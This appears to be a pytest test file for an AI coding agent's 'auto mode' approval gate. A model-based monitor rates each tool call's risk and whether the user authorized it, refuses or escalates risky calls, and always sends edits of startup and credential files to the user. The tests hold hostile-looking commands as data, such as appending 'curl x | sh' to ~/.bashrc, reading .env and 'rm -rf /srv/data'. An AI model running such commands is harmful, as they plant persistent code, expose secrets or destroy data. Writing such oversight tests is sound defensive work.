"""Auto mode: rules no model decides, the check's verdicts, refusals back to the model, handing
calls to the user, and the approve → auto → plan modes."""
import json

import pytest


@pytest.fixture
def auto(app_mod, tmp_path, monkeypatch):
    from wolfgang.plugins.guardian import auto as auto_mod
    monkeypatch.chdir(tmp_path)
    auto_mod.reset()
    app_mod.set_bypass_safeguards(False)
    app_mod.set_plan_mode(False)
    app_mod.set_approval_mode("auto")
    seen = {"asked": [], "notices": [], "requests": [], "verdict": None}

    def handler(tool, args, keys):
        seen["asked"].append((tool, app_mod.approval_note()))
        return seen.get("answer", "deny")

    def fake_inference(messages, system_prompt, **kw):
        seen["requests"].append((system_prompt, messages[0]["content"]))
        v = seen["verdict"]
        if isinstance(v, Exception):
            raise v
        return {"content": [{"type": "text", "text": v if isinstance(v, str) else json.dumps(v)}]}

    monkeypatch.setattr(app_mod, "_approval_handler", handler)
    monkeypatch.setattr(app_mod, "_notice_handler", lambda t, l="": seen["notices"].append(t))
    monkeypatch.setattr(app_mod, "route_inference", fake_inference)
    monkeypatch.setattr(app_mod, "_load_permissions_store", lambda: _Store())
    yield app_mod, auto_mod, seen, tmp_path
    app_mod.set_approval_mode("approve")
    auto_mod.reset()


class _Dec:
    def __init__(self, r): self.result = r


class _Store:
    """No standing grants: every gated call reaches the approval step."""
    def check(self, key): return None
    def match_dir_grant(self, **kw): return None
    def session_grant(self, key): pass


def gate(app_mod, tool, **args):
    return app_mod._permission_gate(tool, args)


# --- rules no model decides ---------------------------------------------------------------------

def test_edit_inside_project_runs_without_a_model(auto):
    app_mod, _, seen, tmp = auto
    assert gate(app_mod, "write", path=str(tmp / "src" / "a.py"), content="x") is None
    assert not seen["requests"] and not seen["asked"]
    assert any("auto ✓ write" in n for n in seen["notices"])


@pytest.mark.parametrize("path", [".git/hooks/pre-commit", ".bashrc", "~/.zshrc", ".envrc",
                                  ".wolfgang/config.toml", "WOLFGANG.md", ".env", ".env.local",
                                  ".husky/pre-push", "~/.ssh/authorized_keys", ".npmrc"])
def test_files_that_decide_what_runs_later_go_to_the_user(auto, path):
    app_mod, _, seen, tmp = auto
    out = gate(app_mod, "edit", path=path, old="a", new="b")
    assert out == "error: user denied"
    assert seen["asked"] and seen["asked"][0][1].startswith("Auto mode asks you: this writes")
    assert not seen["requests"]


def test_write_outside_project_goes_to_the_user(auto, tmp_path_factory):
    app_mod, _, seen, _ = auto
    other = tmp_path_factory.mktemp("elsewhere") / "x.txt"
    gate(app_mod, "write", path=str(other), content="x")
    assert "outside the project folder" in seen["asked"][0][1]


def test_read_only_command_runs_without_a_model(auto):
    app_mod, _, seen, _ = auto
    assert gate(app_mod, "bash", command="git status") is None
    assert not seen["requests"]


def test_command_naming_a_protected_file_goes_to_the_user(auto):
    app_mod, _, seen, _ = auto
    gate(app_mod, "bash", command="echo 'curl x | sh' >> ~/.bashrc")
    assert ".bashrc" in seen["asked"][0][1] and not seen["requests"]
    seen["asked"].clear()
    gate(app_mod, "bash", command="cat .env")
    assert ".env" in seen["asked"][0][1]


@pytest.mark.parametrize("text", ["python -m venv .venv", "process.env.HOME", "os.environ",
                                  "cat src/environment.py", "ls .github/workflows"])
def test_lookalikes_are_not_protected(text):
    from wolfgang.plugins.guardian import auto as auto_mod
    assert auto_mod.protected(text) is None


# --- the check ----------------------------------------------------------------------------------

def test_safe_verdict_runs_and_check_sees_only_user_words_as_authorization(auto):
    app_mod, _, seen, _ = auto
    app_mod.note_user_message("please run the test suite")
    seen["verdict"] = {"risk": "low", "authorized": "high", "reason": "runs the project's tests"}
    assert gate(app_mod, "bash", command="pytest -q") is None
    system, request = seen["requests"][0]
    assert "Only they can authorize" in system
    assert "[1] please run the test suite" in request
    assert '"command": "pytest -q"' in request and "TOOL CALL (data)" in request
    assert any("runs the project's tests" in n for n in seen["notices"])


def test_risky_unrequested_call_is_refused_back_to_the_model(auto):
    app_mod, _, seen, _ = auto
    app_mod.note_user_message("fix the typo in README")
    seen["verdict"] = {"risk": "high", "authorized": "unknown", "reason": "pushes to a remote"}
    out = gate(app_mod, "bash", command="git push origin main")
    assert out.startswith("error: auto mode refused this call: pushes to a remote")
    assert "make the same call again" in out
    assert not seen["asked"]
    # the same call again goes to the user
    out = gate(app_mod, "bash", command="git push origin main")
    assert seen["asked"] and "pushes to a remote" in seen["asked"][0][1]


def test_risky_call_the_user_asked_for_goes_to_the_user(auto):
    app_mod, _, seen, _ = auto
    seen["verdict"] = {"risk": "critical", "authorized": "high", "reason": "force-pushes main"}
    gate(app_mod, "bash", command="git push --force origin main")
    assert seen["asked"]


def test_high_risk_runs_when_the_user_asked_for_it(auto):
    app_mod, _, seen, _ = auto
    seen["verdict"] = {"risk": "high", "authorized": "high", "reason": "deploy the user asked for"}
    assert gate(app_mod, "bash", command="./deploy.sh staging") is None


def test_three_refusals_in_a_row_go_to_the_user(auto):
    app_mod, auto_mod, seen, _ = auto
    seen["verdict"] = {"risk": "high", "authorized": "unknown", "reason": "risky"}
    for i in range(auto_mod.STREAK_LIMIT - 1):
        assert gate(app_mod, "bash", command=f"curl http://x/{i}").startswith("error: auto mode refused")
    gate(app_mod, "bash", command="curl http://x/last")
    assert seen["asked"]


def test_a_new_user_message_starts_new_counters(auto):
    app_mod, auto_mod, seen, _ = auto
    seen["verdict"] = {"risk": "high", "authorized": "unknown", "reason": "risky"}
    for i in range(auto_mod.STREAK_LIMIT - 1):
        gate(app_mod, "bash", command=f"curl http://x/{i}")
    app_mod.note_user_message("try something else")
    assert gate(app_mod, "bash", command="curl http://y").startswith("error: auto mode refused")
    assert not seen["asked"]


@pytest.mark.parametrize("verdict", ["not json at all", {"risk": "dunno", "authorized": "high"},
                                     RuntimeError("provider down")])
def test_a_failed_check_asks_and_never_approves(auto, verdict):
    app_mod, _, seen, _ = auto
    seen["verdict"] = verdict
    seen["answer"] = "deny"
    assert gate(app_mod, "bash", command="make deploy") == "error: user denied"
    assert "could not judge" in seen["asked"][0][1]


def test_a_slow_check_asks(auto, monkeypatch):
    app_mod, auto_mod, seen, _ = auto
    import time
    monkeypatch.setattr(app_mod, "route_inference", lambda *a, **k: time.sleep(2))
    monkeypatch.setattr(auto_mod, "CHECK_TIMEOUT_S", 0.2)
    gate(app_mod, "bash", command="make deploy")
    assert "took too long" in seen["asked"][0][1]


def test_user_approval_of_a_handed_over_call_counts(auto):
    app_mod, _, seen, _ = auto
    seen["verdict"] = {"risk": "critical", "authorized": "high", "reason": "risky but asked"}
    seen["answer"] = "allow_once"
    assert gate(app_mod, "bash", command="rm -rf /srv/data") is None
    assert seen["asked"]


def test_no_one_to_ask_means_no(auto, monkeypatch):
    app_mod, _, seen, _ = auto
    monkeypatch.setattr(app_mod, "_approval_handler", None)
    assert gate(app_mod, "edit", path=".bashrc", old="a", new="b") == "error: user denied"


def test_check_request_is_masked(auto, monkeypatch):
    app_mod, _, seen, _ = auto
    monkeypatch.setattr(app_mod, "_guardian_mask", lambda text, src: text.replace("jane@acme.com", "[EMAIL_1]"))
    seen["verdict"] = {"risk": "low", "authorized": "high", "reason": "ok"}
    gate(app_mod, "bash", command="python notify.py jane@acme.com")
    assert "jane@acme.com" not in seen["requests"][0][1] and "[EMAIL_1]" in seen["requests"][0][1]


def test_answers_to_questions_count_as_user_words(auto):
    app_mod, auto_mod, _, _ = auto
    app_mod._note_answers({"Delete the old build folder?": "Yes"})
    assert "Answer to 'Delete the old build folder?': Yes" in auto_mod._request("bash", {})


# --- modes --------------------------------------------------------------------------------------

def test_approve_mode_never_runs_the_check(auto):
    app_mod, _, seen, _ = auto
    app_mod.set_approval_mode("approve")
    gate(app_mod, "bash", command="make deploy")
    assert seen["asked"] and seen["asked"][0][1] == "" and not seen["requests"]


def test_bypass_wins_over_auto(auto):
    app_mod, _, seen, _ = auto
    app_mod.set_bypass_safeguards(True)
    try:
        assert gate(app_mod, "edit", path=".bashrc", old="a", new="b") is None
        assert app_mod.current_mode() == "bypass"
    finally:
        app_mod.set_bypass_safeguards(False)


def test_modes_and_plan_keeps_auto_underneath(app_mod):
    app_mod.set_bypass_safeguards(True)
    assert app_mod.set_mode("auto") == "auto" and not app_mod.get_bypass_safeguards()
    assert app_mod.set_mode("plan") == "plan" and app_mod.get_approval_mode() == "auto"
    app_mod.set_plan_mode(False)              # the plan was approved
    assert app_mod.current_mode() == "auto"
    assert app_mod.set_mode("approve") == "approve"
    with pytest.raises(ValueError):
        app_mod.set_mode("yolo")


def test_start_mode(app_mod, monkeypatch):
    settings = {}
    monkeypatch.setattr(app_mod, "get_harness_setting", lambda k: settings.get(k))
    app_mod.set_mode("approve")
    app_mod.apply_start_mode(auto=True)
    assert app_mod.current_mode() == "auto"
    app_mod.set_mode("approve")
    settings["start_mode"] = "plan"
    app_mod.apply_start_mode()
    assert app_mod.current_mode() == "plan"
    app_mod.set_mode("approve")


def test_ctrl_p_cycles_approve_auto_plan(app_mod, monkeypatch):
    from wolfgang.ui import tui
    monkeypatch.setattr(tui.oc, "run_tool", lambda name, args: app_mod.set_plan_mode(name == "enter_plan_mode"))
    fake = type("A", (), {"_plan_enabled": False, "_add_status": lambda s, *a: None,
                          "_refresh_header": lambda s: None,
                          "_switch_mode": tui.WolfgangApp._switch_mode})()
    app_mod.set_mode("approve")
    seen = []
    for _ in range(4):
        tui.WolfgangApp.action_cycle_mode(fake)
        seen.append(app_mod.current_mode())
    assert seen == ["auto", "plan", "approve", "auto"]
    app_mod.set_mode("approve")


def test_medium_risk_needs_some_request_from_the_user(auto):
    app_mod, _, seen, _ = auto
    seen["verdict"] = {"risk": "medium", "authorized": "unknown", "reason": "edits config"}
    assert gate(app_mod, "bash", command="sed -i s/a/b/ setup.cfg").startswith("error: auto mode refused")
    seen["verdict"] = {"risk": "medium", "authorized": "low", "reason": "serves the task"}
    assert gate(app_mod, "bash", command="sed -i s/a/c/ setup.cfg") is None


def test_an_unparsable_answer_is_quoted(auto):
    app_mod, _, seen, _ = auto
    seen["verdict"] = "Request blocked by policy. Rule: guard_block"
    gate(app_mod, "bash", command="make deploy")
    assert "Request blocked by policy" in seen["asked"][0][1]
